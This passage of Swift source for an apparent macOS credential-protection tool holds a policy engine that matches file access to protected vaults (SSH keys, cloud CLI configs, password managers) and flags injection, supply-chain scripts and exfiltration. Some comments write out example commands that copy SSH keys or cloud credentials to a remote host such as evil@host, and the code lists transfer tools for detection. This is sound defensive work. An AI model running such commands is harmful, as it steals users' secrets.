import Darwin
import Foundation

public struct PolicyDecision: Equatable, Sendable {
    public var vault: ProtectedVault
    public var touchedPath: String
    public var operation: String
    public var verdict: AccessVerdict
    public var threatKind: ThreatKind
    public var reason: String
    public var matchedRuleID: UUID?

    public init(
        vault: ProtectedVault,
        touchedPath: String,
        operation: String,
        verdict: AccessVerdict,
        threatKind: ThreatKind,
        reason: String,
        matchedRuleID: UUID? = nil
    ) {
        self.vault = vault
        self.touchedPath = touchedPath
        self.operation = operation
        self.verdict = verdict
        self.threatKind = threatKind
        self.reason = reason
        self.matchedRuleID = matchedRuleID
    }
}

public final class PolicyEngine: @unchecked Sendable {
    public init() {}

    /// Matches a filesystem path to a configured `ProtectedVault`, if any.
    public func matchingVault(
        forPath rawPath: String,
        in vaults: [ProtectedVault],
        homeDirectory: String = FileManager.default.homeDirectoryForCurrentUser.path
    ) -> ProtectedVault? {
        matchingVault(forPath: rawPath, in: vaults, homeDirectory: homeDirectory, normalizedPrefixes: nil)
    }

    func matchingVault(
        forPath rawPath: String,
        in vaults: [ProtectedVault],
        homeDirectory: String,
        normalizedPrefixes: [[String]]?
    ) -> ProtectedVault? {
        let normalized = Self.normalizePath(rawPath, homeDirectory: homeDirectory)
        guard !normalized.isEmpty else { return nil }

        // Map active `SSH_AUTH_SOCK` UNIX domain sockets (`launchd` ssh-agent, `/tmp/ssh-*/agent.*`,
        // `gpg-agent --enable-ssh` `S.gpg-agent.ssh`, 1Password `agent.sock`, Secretive `socket.ssh`) directly to `shell.ssh`
        // so legitimate SSH clients (`ssh`, `ssh-add`, `scp`, `sftp`, `git`) are audited as authorized owners while
        // unauthorized processes connecting to `SSH_AUTH_SOCK` are caught as `.sshAgentAbuse`.
        let isAgentSocket = ProcessInspector.isSSHAgentSocketPath(normalized, homeDirectory: homeDirectory)
        if isAgentSocket,
           vaults.contains(where: { $0.id == "shell.ssh" && $0.mode == .disabled }) {
            // When SSH vault monitoring is explicitly disabled, never route container-hosted `SSH_AUTH_SOCK` sockets
            // (e.g. 1Password `agent.sock` or GnuPG `S.gpg-agent.ssh`) into `pm.1password` or `shell.gnupg`.
            return nil
        }

        // User-defined custom vaults override built-in catalog vaults, while among custom vaults longer
        // (more specific) path prefixes win first so a child custom vault with designated owners is never
        // shadowed by a broader parent ownerless custom vault.
        var bestMatch: (vault: ProtectedVault, score: (Int, Int, Int, Int))?

        for (index, vault) in vaults.enumerated() where vault.mode != .disabled {
            if isAgentSocket && vault.id == "shell.ssh" {
                if bestMatch == nil || bestMatch!.score.0 < 1 {
                    bestMatch = (vault, (1, 0, 0, 0))
                }
                continue
            }
            let allowsRuntimeCacheSkip = (vault.category == .browser || vault.category == .mailClient || vault.category == .passwordManager)
                && vault.id != "pm.thieftblock"
                && !vault.isOwnerlessCustomVault
            let prefixes = normalizedPrefixes?[index] ?? Self.effectiveVaultPrefixes(
                for: vault,
                homeDirectory: homeDirectory
            )
            for normCandidate in prefixes {
                if vault.isAgentWorkspace
                    ? AgentWorkspacePathPolicy.contains(normalized, root: normCandidate)
                    : Self.pathMatchesVaultPrefix(normalized, vaultPrefix: normCandidate) {
                    // Evaluate runtime cache exclusions strictly on the subpath relative to `normCandidate` (never on ancestor
                    // components of `homeDirectory` or a symlink-relocated profile root such as `/tmp/Crashpad/Chrome` — CWE-863).
                    if allowsRuntimeCacheSkip {
                        let relativeSubpath = String(normalized.dropFirst(normCandidate.count))
                        if Self.isNonSecretRuntimeCacheSubpath(relativeSubpath, vaultID: vault.id) {
                            continue
                        }
                    }
                    let topPriorityTier: Int
                    switch vault.category {
                    case .canaryTrap:
                        topPriorityTier = 2
                    case .agentWorkspace:
                        topPriorityTier = -1
                    default:
                        topPriorityTier = (vault.id == "pm.thieftblock") ? 1 : 0
                    }
                    let customSpecialization = (vault.category == .custom) ? 1 : 0
                    let score = (topPriorityTier, normCandidate.count, customSpecialization, vault.isOwnerlessCustomVault ? 1 : 0)
                    if bestMatch == nil || score > bestMatch!.score {
                        bestMatch = (vault, score)
                    }
                }
            }
        }
        return bestMatch?.vault
    }

    public static func pathMatchesVaultPrefix(_ normalizedPath: String, vaultPrefix: String) -> Bool {
        // Reject unrelated profiles without allocating a slash-suffixed copy of every catalog path.
        guard normalizedPath.hasPrefix(vaultPrefix) else { return false }
        if normalizedPath == vaultPrefix || normalizedPath.hasPrefix(vaultPrefix + "/") {
            return true
        }
        // Also cover named S3cmd multi-account profile files (~/.s3cfg-glacier, ~/.s3cfg-linode, ~/.s3cfg.prod)
        if vaultPrefix.hasSuffix("/.s3cfg") {
            if normalizedPath.hasPrefix(vaultPrefix + "-")
                || normalizedPath.hasPrefix(vaultPrefix + ".")
                || normalizedPath.hasPrefix(vaultPrefix + "_") {
                return true
            }
        }
        return false
    }

    /// Determines whether an `EndpointSecurity` pre-open request from an unidentified/exited actor may proceed:
    /// fails closed (`false`) in `.armedHold` / `.strictStop` and allows (`true`) in `.watchOnly` / `.disabled` or non-vault paths.
    public func allowsUnidentifiedOpen(
        path: String,
        vaults: [ProtectedVault],
        globalMode: VaultProtectionMode,
        homeDirectory: String = FileManager.default.homeDirectoryForCurrentUser.path,
        normalizedPrefixes: [[String]]? = nil
    ) -> Bool {
        guard globalMode != .disabled else { return true }
        guard let vault = matchingVault(
            forPath: path,
            in: vaults,
            homeDirectory: homeDirectory,
            normalizedPrefixes: normalizedPrefixes
        ) else {
            return true
        }
        switch Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: vault.mode) {
        case .armedHold, .strictStop:
            return false
        case .watchOnly, .disabled:
            return true
        }
    }

    /// Evaluates whether `actor` is allowed to perform `operation` on `touchedPath`.
    public func evaluateFileAccess(
        actor: ProcessInfoRecord,
        touchedPath: String,
        operation: String = "reads",
        detectionLayer: String? = nil,
        vaults: [ProtectedVault],
        rules: [TrustRule],
        globalMode: VaultProtectionMode = .armedHold,
        homeDirectory: String = FileManager.default.homeDirectoryForCurrentUser.path,
        normalizedPrefixes: [[String]]? = nil,
        now: Date = Date(),
        callerSignatureInspector: ((Int32, UInt64, UInt64, String) -> CodeSignatureSummary)? = nil
    ) -> PolicyDecision? {
        evaluateFileAccessInternal(
            actor: actor,
            touchedPath: touchedPath,
            operation: operation,
            vaults: vaults,
            rules: rules,
            globalMode: globalMode,
            homeDirectory: homeDirectory,
            normalizedPrefixes: normalizedPrefixes,
            now: now,
            fromPayloadMatch: false,
            directVNodeOpen: detectionLayer == "VNode/libproc" && operation == "open file observed",
            readOnlyDirectory: detectionLayer == "VNode/libproc" && operation == FileAccessMonitor.directoryOperation,
            callerSignatureInspector: callerSignatureInspector
        )
    }

    private func evaluateFileAccessInternal(
        actor: ProcessInfoRecord,
        touchedPath: String,
        operation: String,
        vaults: [ProtectedVault],
        rules: [TrustRule],
        globalMode: VaultProtectionMode,
        homeDirectory: String,
        normalizedPrefixes: [[String]]? = nil,
        now: Date,
        fromPayloadMatch: Bool,
        directVNodeOpen: Bool = false,
        readOnlyDirectory: Bool = false,
        callerSignatureInspector: ((Int32, UInt64, UInt64, String) -> CodeSignatureSummary)? = nil
    ) -> PolicyDecision? {
        guard globalMode != .disabled else { return nil }
        guard let initialVault = matchingVault(
            forPath: touchedPath,
            in: vaults,
            homeDirectory: homeDirectory,
            normalizedPrefixes: normalizedPrefixes
        ) else {
            return nil
        }

        var vault = initialVault
        var workspaceLinkTarget: String? = nil
        var escapedWorkspaceWithoutTargetVault = false

        // Resolve the observation once. Never move the registered boundary if the folder is replaced.
        var canonicalTarget: String?
        if initialVault.category == .agentWorkspace {
            let normalizedLexical = Self.normalizePath(touchedPath, homeDirectory: homeDirectory)
            canonicalTarget = AgentWorkspacePathPolicy.canonicalPath(for: touchedPath, homeDirectory: homeDirectory)
            if let target = canonicalTarget, target != normalizedLexical,
               let resolvedVault = matchingVault(forPath: target, in: vaults, homeDirectory: homeDirectory),
               resolvedVault.id != initialVault.id {
                vault = resolvedVault
                workspaceLinkTarget = target
            } else if let target = canonicalTarget, target != normalizedLexical,
                      !initialVault.resolvedPaths(homeDirectory: homeDirectory).contains(where: {
                          AgentWorkspacePathPolicy.contains(target, root: $0)
                      }) {
                workspaceLinkTarget = target
                escapedWorkspaceWithoutTargetVault = true
            }
        }

        let effectiveMode = Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: vault.mode)
        guard effectiveMode != .disabled else { return nil }

        // 0. Verified ThieftBlock self-handoff during in-place update restart (strictly pinned to Apple Developer ID Team 74K56878JF, zero injection flags)
        if !vault.isOwnerlessCustomVault, actor.suspiciousFlags.isEmpty,
           actor.codeSignature.hasVerifiedDeveloperTeam,
           actor.codeSignature.teamID == AutoUpdateSecurityPolicy.expectedTeamID,
           actor.codeSignature.bundleID == AutoUpdateSecurityPolicy.expectedBundleID {
            return nil
        }

        // 1. Explicit User Trust Rules (Deny overrides Allow)
        let matchingRules = rules.filter {
            if vault.isAgentWorkspace && $0.action == .allow && $0.workspaceScope == nil { return false }
            return $0.matchesResolvedAccess(
                actor: actor,
                targetVaultID: vault.id,
                canonicalTarget: canonicalTarget,
                now: now
            )
        }
        if let denyRule = matchingRules.first(where: { $0.action == .deny }) {
            let verdict: AccessVerdict = (effectiveMode == .watchOnly) ? .watched : .stopped
            return PolicyDecision(
                vault: vault,
                touchedPath: touchedPath,
                operation: operation,
                verdict: verdict,
                threatKind: escapedWorkspaceWithoutTargetVault ? .symlinkOrAliasBypass : .unauthorizedVaultAccess,
                reason: "Explicitly blocked by user deny rule for \(actor.processName).",
                matchedRuleID: denyRule.id
            )
        }
        if escapedWorkspaceWithoutTargetVault, let escapedTarget = workspaceLinkTarget {
            return PolicyDecision(
                vault: vault,
                touchedPath: touchedPath,
                operation: operation,
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .symlinkOrAliasBypass,
                reason: "\(actor.displayChain) followed workspace link '\(touchedPath)' outside workspace boundary \(vault.name) to '\(escapedTarget)'."
            )
        }
        let multiToolScopedVaultIDs: Set<String> = [
            "shell.tokens", "shell.cloudkube", "shell.ai_agents", "shell.cloud_clis", "shell.aws"
        ]
        if let allowRule = matchingRules.first(where: { rule in
            guard rule.action == .allow,
                  (!vault.isOwnerlessCustomVault || rule.vaultID == vault.id) else {
                return false
            }
            if rule.keychainLookup != nil,
               vault.id == "pm.keychain",
               !Self.isDefaultKeychainSearchListFile(touchedPath, homeDirectory: homeDirectory) {
                return false
            }
            if rule.allowedPID == nil,
               multiToolScopedVaultIDs.contains(vault.id),
               let scopedCLI = Self.resolveScopedRuleCLITool(for: actor, in: vault),
               !Self.cliMatchesScopedVaultTarget(
                   processName: scopedCLI,
                   vaultID: vault.id,
                   touchedPath: touchedPath,
                   homeDirectory: homeDirectory
               ) {
                return false
            }
            return true
        }) {
            return PolicyDecision(
                vault: vault,
                touchedPath: touchedPath,
                operation: operation,
                verdict: .allowed,
                threatKind: .trustedRule,
                reason: allowRule.workspaceScope != nil
                    ? "Permitted by temporary workspace task rule for \(actor.processName) in \(vault.name)."
                    : "Permitted by active trust rule for \(actor.processName).",
                matchedRuleID: allowRule.id
            )
        }

        // 2. Canary Honeypot Tripwire: no process legitimately reads canary files
        if vault.category == .canaryTrap {
            return PolicyDecision(
                vault: vault,
                touchedPath: touchedPath,
                operation: operation,
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .canaryTripwire,
                reason: "\(actor.processName) touched decoy canary tripwire \(touchedPath)."
            )
        }

        // 3. Anti-Injection & Debug Flag Abuse (DYLD_INSERT_LIBRARIES / ELECTRON_RUN_AS_NODE / --remote-debugging-port)
        if actor.hasInjectionOrDebugAbuse {
            let flags = actor.suspiciousFlags.joined(separator: ", ")
            return PolicyDecision(
                vault: vault,
                touchedPath: touchedPath,
                operation: operation,
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .codeInjectionOrFlagAbuse,
                reason: "\(actor.processName) carries dangerous runtime injection/debug flags (\(flags))."
            )
        }

        if readOnlyDirectory,
           Self.isXProtectDirectoryInspection(actor, vault: vault, path: touchedPath, home: homeDirectory) {
            return PolicyDecision(vault: vault, touchedPath: touchedPath, operation: operation,
                                  verdict: .allowed, threatKind: .ownerAccess,
                                  reason: "Verified XProtect inspected a \(vault.name) directory read-only.")
        }

        // 4. Verify Genuine Vault Owner Identity
        switch verifyOwner(
            actor: actor,
            vault: vault,
            touchedPath: touchedPath,
            homeDirectory: homeDirectory,
            directVNodeOpen: directVNodeOpen,
            callerSignatureInspector: callerSignatureInspector
        ) {
        case .authorizedOwner(let note):
            if !fromPayloadMatch,
               let transferReason = Self.ownerToolTransferReason(
                   processName: actor.processName,
                   arguments: actor.arguments,
                   matchedPath: touchedPath,
                   homeDirectory: homeDirectory,
                   isDirectFileOpen: true,
                   stdinRegularFilePath: actor.stdinRegularFilePath
               ) {
                return PolicyDecision(
                    vault: vault,
                    touchedPath: touchedPath,
                    operation: "exfiltrates",
                    verdict: Self.unauthorizedVerdict(for: effectiveMode),
                    threatKind: .heuristicDataLeak,
                    reason: "Active data-leak block: \(actor.displayChain) is an owner of \(vault.name) but \(transferReason)."
                )
            }
            return PolicyDecision(
                vault: vault,
                touchedPath: touchedPath,
                operation: operation,
                verdict: .allowed,
                threatKind: .ownerAccess,
                reason: note
            )
        case .hijackedImpersonator(let hijackReason):
            return PolicyDecision(
                vault: vault,
                touchedPath: touchedPath,
                operation: operation,
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .hijackedOrTamperedApp,
                reason: hijackReason
            )
        case .supplyChainAbuse(let pkgManager):
            return PolicyDecision(
                vault: vault,
                touchedPath: touchedPath,
                operation: operation,
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .supplyChainScript,
                reason: "Package manager run (\(pkgManager)) spawned \(actor.processName) reaching for \(vault.name)."
            )
        case .unverifiedUserWritableOwner(let reason):
            return PolicyDecision(
                vault: vault,
                touchedPath: touchedPath,
                operation: operation,
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .unauthorizedVaultAccess,
                reason: reason
            )
        case .notOwner:
            break
        }

        // 5. Non-owner process reaching for protected vault
        let isAgentSocket = ProcessInspector.isSSHAgentSocketPath(touchedPath, homeDirectory: homeDirectory)
        let threatKind: ThreatKind
        if workspaceLinkTarget != nil {
            threatKind = .symlinkOrAliasBypass
        } else if actor.supplyChainManager != nil && vault.category != .agentWorkspace {
            threatKind = .supplyChainScript
        } else if isAgentSocket {
            threatKind = .sshAgentAbuse
        } else {
            threatKind = .unauthorizedVaultAccess
        }

        let reason: String
        if let linkDest = workspaceLinkTarget {
            reason = "\(actor.displayChain) accessed \(vault.name) through workspace link '\(touchedPath)' -> '\(linkDest)'."
        } else if let pkg = actor.supplyChainManager, vault.category != .agentWorkspace {
            reason = "Supply-chain script (\(pkg) › \(actor.processName)) attempted to access \(vault.name)."
        } else if isAgentSocket {
            reason = "\(actor.displayChain) attempted unauthorized connection to SSH agent socket (SSH_AUTH_SOCK: \(touchedPath))."
        } else if vault.category == .agentWorkspace {
            let attribution = AgentAttribution.analyze(actor)
            switch attribution.agentState {
            case .identified(let cat, let agentName, _):
                reason = "\(agentName) (\(cat.rawValue)) accessed workspace boundary \(vault.name) via \(actor.effectiveDisplayName)."
            case .unknownSharedHost(let host):
                reason = "Process \(actor.effectiveDisplayName) under shared plugin host \(host.name) accessed workspace boundary \(vault.name) (agent attribution unknown)."
            case .unknownAmbiguousAncestry:
                reason = "\(actor.effectiveDisplayName) accessed workspace boundary \(vault.name) with ambiguous process ancestry (agent attribution unknown)."
            case .unknown:
                reason = "\(actor.displayChain) accessed workspace boundary \(vault.name) without an active workspace task approval."
            }
        } else {
            reason = "\(actor.displayChain) is not an authorized owner of \(vault.name)."
        }

        return PolicyDecision(
            vault: vault,
            touchedPath: touchedPath,
            operation: isAgentSocket ? "connects" : operation,
            verdict: Self.unauthorizedVerdict(for: effectiveMode),
            threatKind: threatKind,
            reason: reason
        )
    }

    /// Evaluates a CLI/script argument or body target resolved by `CommandPayloadAnalyzer`.
    public func evaluatePayloadMatch(
        actor: ProcessInfoRecord,
        match: PayloadTargetMatch,
        vaults: [ProtectedVault],
        rules: [TrustRule],
        globalMode: VaultProtectionMode = .armedHold,
        homeDirectory: String = FileManager.default.homeDirectoryForCurrentUser.path,
        normalizedPrefixes: [[String]]? = nil,
        now: Date = Date()
    ) -> PolicyDecision? {
        guard var decision = evaluateFileAccessInternal(
            actor: actor,
            touchedPath: match.matchedPath,
            operation: match.isScriptBodyMatch ? "scripts" : "reads",
            vaults: vaults,
            rules: rules,
            globalMode: globalMode,
            homeDirectory: homeDirectory,
            normalizedPrefixes: normalizedPrefixes,
            now: now,
            fromPayloadMatch: true
        ) else {
            return nil
        }

        // Built-in vault owners (scp, sftp, git, aws, gh, kubectl, ...) are trusted to USE their credentials, not to ship
        // the credential files themselves to a remote destination. User-created trust rules (`.trustedRule`) are not overridden.
        if decision.verdict == .allowed,
           decision.threatKind == .ownerAccess,
           (!match.isScriptBodyMatch || actor.processName.lowercased() == "sftp"),
           let transferReason = Self.ownerToolTransferReason(
               processName: actor.processName,
               arguments: actor.arguments,
               matchedPath: match.matchedPath,
               rawArgument: match.rawArgument,
               homeDirectory: homeDirectory,
               isDirectFileOpen: match.isScriptBodyMatch && actor.processName.lowercased() == "sftp",
               stdinRegularFilePath: actor.stdinRegularFilePath
           ) {
            let effectiveMode = Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: decision.vault.mode)
            decision.verdict = Self.unauthorizedVerdict(for: effectiveMode)
            decision.threatKind = .heuristicDataLeak
            decision.operation = "exfiltrates"
            decision.reason = "Active data-leak block: \(actor.displayChain) is an owner of \(decision.vault.name) but \(transferReason)."
            return decision
        }

        if decision.verdict != .allowed {
            if let exfilSink = ExfiltrationHeuristicEngine.detectActiveNetworkExfiltrationSink(
                processName: actor.processName,
                arguments: actor.arguments
            ) {
                decision.threatKind = .heuristicDataLeak
                decision.operation = "exfiltrates"
                decision.reason = "Active data-leak block: \(actor.displayChain) attempted to transmit \(decision.vault.name) (\(match.matchedPath)) via \(exfilSink)."
            } else if match.isSymlinkAlias && decision.threatKind == .unauthorizedVaultAccess {
                decision.threatKind = .symlinkOrAliasBypass
                decision.reason = "\(actor.displayChain) accessed \(decision.vault.name) through symlink alias '\(match.rawArgument)'."
            } else if match.isScriptBodyMatch && decision.threatKind == .unauthorizedVaultAccess {
                decision.threatKind = .shellOrScriptSecretAccess
                decision.reason = "Script/command executed by \(actor.displayChain) targets protected secret \(match.matchedPath)."
            }
        }
        return decision
    }

    // MARK: - Owner-Tool Transfer Detection

    private static let versionableCLIToolNames: Set<String> = [
        "gh", "psql", "pg_dump", "pg_restore", "mysql", "mysqldump",
        "gpg", "kubectl", "helm", "k9s", "terraform", "tofu",
        "cargo", "docker", "aws", "sam", "az", "gcloud", "gsutil", "bq",
        "git", "ssh", "scp", "sftp", "bun", "uv", "op"
    ]

    /// Maps version-suffixed CLI binary names (such as `gh-2.103.3`, `psql-17`, `gpg-2.4`) back to their canonical
    /// tool identifier without altering hyphenated sub-tools (`ssh-keygen`, `git-remote-https`, `docker-buildx`).
    public static func canonicalVersionedCLIToolName(_ rawName: String) -> String {
        if versionableCLIToolNames.contains(rawName) {
            return rawName
        }
        let lower = rawName.lowercased()
        if versionableCLIToolNames.contains(lower) {
            return lower
        }
        guard let dashIdx = lower.firstIndex(of: "-") else {
            return rawName
        }
        let base = String(lower[..<dashIdx])
        let suffix = lower[lower.index(after: dashIdx)...]
        guard versionableCLIToolNames.contains(base),
              let firstChar = suffix.first,
              firstChar.isASCII && firstChar.isNumber,
              suffix.allSatisfy({ $0.isASCII && ($0.isNumber || $0.isLetter || $0 == "." || $0 == "_" || $0 == "-") }) else {
            return rawName
        }
        return base
    }

    /// Recognizes official `#!` / wrapper CLI tools (`npm`, `pnpm`, `yarn`, `twine`, `gem`, `bundle`, `composer`,
    /// `az`, `gcloud`, `gsutil`, `bq`, `aws`, `sam`) executed under their language runtime (`node`, `python*`, `ruby*`, `php*`).
    /// Never matches inline `-c`/`-e` evaluations or invocations carrying `-r`/`--require`/`--import` preload flags (`CWE-863`).
    static func resolveInterpreterBackedCLITool(
        processName: String,
        arguments: [String]
    ) -> (toolName: String, rawEntrypoint: String, trailingArguments: [String])? {
        guard arguments.count >= 2,
              ProcessInfoRecord.isScriptRunner(executablePath: processName, processName: processName),
              !ProcessInfoRecord.hasInterpreterPreloadOrInteractiveFlags(arguments),
              let rawEntry = ProcessInspector.extractInterpreterEntrypoint(from: arguments),
              !rawEntry.isEmpty else {
            return nil
        }

        let lowerRuntime = processName.lowercased()
        let trailing: [String] = {
            if rawEntry.hasPrefix("module:") {
                if let mIdx = arguments.firstIndex(of: "-m"), mIdx + 2 <= arguments.count {
                    return Array(arguments[(mIdx + 2)...])
                }
                return []
            }
            if let entryIdx = arguments.dropFirst().firstIndex(of: rawEntry) {
                let next = arguments.index(after: entryIdx)
                return next < arguments.endIndex ? Array(arguments[next...]) : []
            }
            return []
        }()

        if lowerRuntime == "node" || lowerRuntime == "nodejs" || lowerRuntime.hasPrefix("node") {
            let base = ProcessInspector.fastLastPathComponent(rawEntry).lowercased()
            let lowerEntry = rawEntry.lowercased()
            if base == "npm-cli.js" || base == "npm" {
                return ("npm", rawEntry, trailing)
            }
            if base == "pnpm.cjs" || base == "pnpm" {
                return ("pnpm", rawEntry, trailing)
            }
            if base == "yarn.js" || base == "yarn" {
                return ("yarn", rawEntry, trailing)
            }
            if base == "vercel" || lowerEntry.contains("/vercel/") {
                return ("vercel", rawEntry, trailing)
            }
            if base == "wrangler" || base == "wrangler.js" || lowerEntry.contains("/wrangler/") {
                return ("wrangler", rawEntry, trailing)
            }
            if base == "supabase" || lowerEntry.contains("/supabase/") {
                return ("supabase", rawEntry, trailing)
            }
            if base == "claude" || lowerEntry.contains("/@anthropic-ai/claude-code/") {
                return ("claude", rawEntry, trailing)
            }
            if base == "codex" || base == "codex.js" || lowerEntry.contains("/@openai/codex/") {
                return ("codex", rawEntry, trailing)
            }
            return nil
        }

        if lowerRuntime.hasPrefix("python") {
            if rawEntry == "module:azure.cli" {
                return ("az", rawEntry, trailing)
            }
            if rawEntry == "module:twine" {
                return ("twine", rawEntry, trailing)
            }
            if rawEntry.hasPrefix("module:huggingface_hub") {
                return ("huggingface-cli", rawEntry, trailing)
            }
            let base = ProcessInspector.fastLastPathComponent(rawEntry).lowercased()
            switch base {
            case "gcloud.py", "gcloud":
                return ("gcloud", rawEntry, trailing)
            case "gsutil.py", "gsutil":
                return ("gsutil", rawEntry, trailing)
            case "bq.py", "bq":
                return ("bq", rawEntry, trailing)
            case "az":
                return ("az", rawEntry, trailing)
            case "aws":
                return ("aws", rawEntry, trailing)
            case "sam":
                return ("sam", rawEntry, trailing)
            case "twine":
                return ("twine", rawEntry, trailing)
            case "huggingface-cli", "hf":
                return ("huggingface-cli", rawEntry, trailing)
            default:
                return nil
            }
        }

        if lowerRuntime.hasPrefix("ruby") {
            let base = ProcessInspector.fastLastPathComponent(rawEntry).lowercased()
            if base == "gem" {
                return ("gem", rawEntry, trailing)
            }
            if base == "bundle" || base == "bundler" {
                return ("bundle", rawEntry, trailing)
            }
            return nil
        }

        if lowerRuntime.hasPrefix("php") {
            let base = ProcessInspector.fastLastPathComponent(rawEntry).lowercased()
            if base == "composer" || base == "composer.phar" {
                return ("composer", rawEntry, trailing)
            }
            return nil
        }

        return nil
    }

    private static func resolveOwnerTransferCLI(
        processName: String,
        arguments: [String]
    ) -> (tool: String, commandTokens: [String]) {
        if let scripted = resolveInterpreterBackedCLITool(processName: processName, arguments: arguments) {
            return (scripted.toolName, scripted.trailingArguments)
        }
        let canon = canonicalVersionedCLIToolName(processName).lowercased()
        let tokens = arguments.count > 1 ? Array(arguments.dropFirst()) : []
        return (canon, tokens)
    }

    /// Returns a human-readable reason when a built-in vault-owner CLI is invoked to transfer an explicitly named vault file
    /// to a remote destination (e.g. `scp ~/.ssh/id_ed25519 evil@host:`, `aws s3 cp ~/.aws/credentials s3://bucket`,
    /// `gh gist create ~/.config/gh/hosts.yml`). Pure argv string analysis (no syscalls) so it is safe on the pre-exec hot path.
    public static func ownerToolTransferReason(
        processName: String,
        arguments: [String],
        matchedPath: String,
        rawArgument: String? = nil,
        homeDirectory: String,
        isDirectFileOpen: Bool = false,
        stdinRegularFilePath: String? = nil
    ) -> String? {
        let resolvedCLI = resolveOwnerTransferCLI(processName: processName, arguments: arguments)
        let tool = resolvedCLI.tool
        let transferTools: Set<String> = ["ssh", "scp", "sftp", "git", "aws", "gh", "kubectl", "gsutil", "gcloud", "az", "docker"]
        guard transferTools.contains(tool) else { return nil }
        let normHome = normalizePath(homeDirectory, homeDirectory: homeDirectory)
        let normMatched = normalizePath(matchedPath, homeDirectory: normHome)
        let displayPath = (normMatched as NSString).abbreviatingWithTildeInPath

        // Owner network/cloud CLIs never read their own local credentials via redirected STDIN (`FD 0`);
        // redirecting a protected secret onto STDIN (`ssh host 'cat > k' < ~/.ssh/id_ed25519`,
        // `aws s3 cp - s3://b/k < ~/.aws/credentials`, `gh gist create - < ~/.config/gh/hosts.yml`) streams the file out (`CWE-863`).
        if let rawStdin = stdinRegularFilePath, !rawStdin.isEmpty,
           !ProcessInspector.isSSHAgentSocketPath(normMatched, homeDirectory: normHome) {
            let normStdin = normalizePath(rawStdin, homeDirectory: normHome)
            let matchesVaultStdin = normStdin == normMatched
                || normStdin.hasPrefix(normMatched + "/")
                || normMatched.hasPrefix(normStdin + "/")
            let isSSHExplicitStdinConfig = (tool == "ssh" && normStdin.hasSuffix("/.ssh/config") && arguments.contains("-F"))
            if matchesVaultStdin && !isSSHExplicitStdinConfig {
                return "had protected credential file \(displayPath) redirected onto standard input for streaming"
            }
        }

        // OpenSSH `sftp` and `scp` delegate SSH authentication to a child `/usr/bin/ssh` process, and `git` delegates SSH
        // transport/signing to `ssh`/`ssh-keygen`; if `sftp` or `scp` directly opens a vault file descriptor (or `git` directly
        // opens a `~/.ssh` file), it is copying, staging, or dumping the credential file itself rather than authenticating (CWE-863).
        if isDirectFileOpen && !ProcessInspector.isSSHAgentSocketPath(normMatched, homeDirectory: normHome) {
            if tool == "sftp" || tool == "scp" {
                return "opened \(displayPath) directly as a file-copy/transfer operand"
            }
            if tool == "git" {
                let sshConfigured = normalizePath("\(normHome)/.ssh", homeDirectory: normHome)
                let matchesSSH = pathMatchesVaultPrefix(normMatched, vaultPrefix: sshConfigured)
                    || (canonicalVaultTargetPath(forNormalizedPath: sshConfigured, homeDirectory: normHome)
                        .map { pathMatchesVaultPrefix(normMatched, vaultPrefix: $0) } ?? false)
                if matchesSSH {
                    return "opened SSH credential file \(displayPath) directly instead of delegating authentication to ssh"
                }
            }
        }
        let tokens = resolvedCLI.commandTokens
        guard !tokens.isEmpty else { return nil }

        func refersToVault(_ rawToken: String) -> Bool {
            var token = rawToken
            if let raw = rawArgument, !raw.isEmpty, token == raw {
                return true
            }
            for scheme in ["fileb://", "file://"] where token.hasPrefix(scheme) {
                token = String(token.dropFirst(scheme.count))
            }
            if token.hasPrefix("@") {
                token = String(token.dropFirst())
            }
            guard !token.isEmpty, !token.hasPrefix("-") else { return false }
            if token.hasPrefix("$HOME/") {
                token = normHome + String(token.dropFirst("$HOME".count))
            } else if token.hasPrefix("${HOME}/") {
                token = normHome + String(token.dropFirst("${HOME}".count))
            }
            if token.hasPrefix("/") || token.hasPrefix("~") {
                let norm = normalizePath(token, homeDirectory: normHome)
                return norm == normMatched
                    || norm.hasPrefix(normMatched + "/")
                    || normMatched.hasPrefix(norm + "/")
            }
            // Relative operand already resolved against the process CWD by CommandPayloadAnalyzer
            var rel = token
            while rel.hasPrefix("./") { rel = String(rel.dropFirst(2)) }
            return !rel.isEmpty && rel != "." && normMatched.hasSuffix("/" + rel)
        }

        func isRemoteSpec(_ token: String) -> Bool {
            let lower = token.lowercased()
            let remoteSchemes = ["scp://", "sftp://", "rsync://", "s3://", "gs://", "az://", "https://", "http://", "ssh://"]
            if remoteSchemes.contains(where: { lower.hasPrefix($0) }) {
                return true
            }
            guard !token.hasPrefix("/"), !token.hasPrefix("."), !token.hasPrefix("~"),
                  let colon = token.firstIndex(of: ":") else {
                return false
            }
            let hostPart = token[..<colon]
            return !hostPart.isEmpty && !hostPart.contains("/")
        }

        /// Splits tokens into positional operands, skipping options and the values of options that take an argument.
        func operands(skippingValuesOf valueOptions: Set<String>) -> [String] {
            var result: [String] = []
            var idx = 0
            var afterDoubleDash = false
            while idx < tokens.count {
                let tok = tokens[idx]
                if !afterDoubleDash && tok == "--" {
                    afterDoubleDash = true
                } else if !afterDoubleDash && tok.hasPrefix("-") && tok.count > 1 {
                    if valueOptions.contains(tok) { idx += 1 }
                } else {
                    result.append(tok)
                }
                idx += 1
            }
            return result
        }

        func tokenOrStructuredFieldRefersToVault(_ candidate: String) -> Bool {
            if refersToVault(candidate) {
                return true
            }
            for clause in candidate.split(separator: ",").map(String.init) {
                if refersToVault(clause) {
                    return true
                }
                if let eq = clause.firstIndex(of: "=") {
                    let rhs = String(clause[clause.index(after: eq)...])
                    if refersToVault(rhs) {
                        return true
                    }
                    // Also handle `key=path` forms like `--from-file=cfg=~/.kube/config`
                    if let secondEq = rhs.firstIndex(of: "=") {
                        let tail = String(rhs[rhs.index(after: secondEq)...])
                        if refersToVault(tail) {
                            return true
                        }
                    }
                }
            }
            if let colon = candidate.firstIndex(of: ":") {
                let lhs = String(candidate[..<colon])
                if (lhs.hasPrefix("/") || lhs.hasPrefix("~") || lhs.hasPrefix("$HOME") || lhs.hasPrefix("${HOME}"))
                    && refersToVault(lhs) {
                    return true
                }
            }
            return false
        }

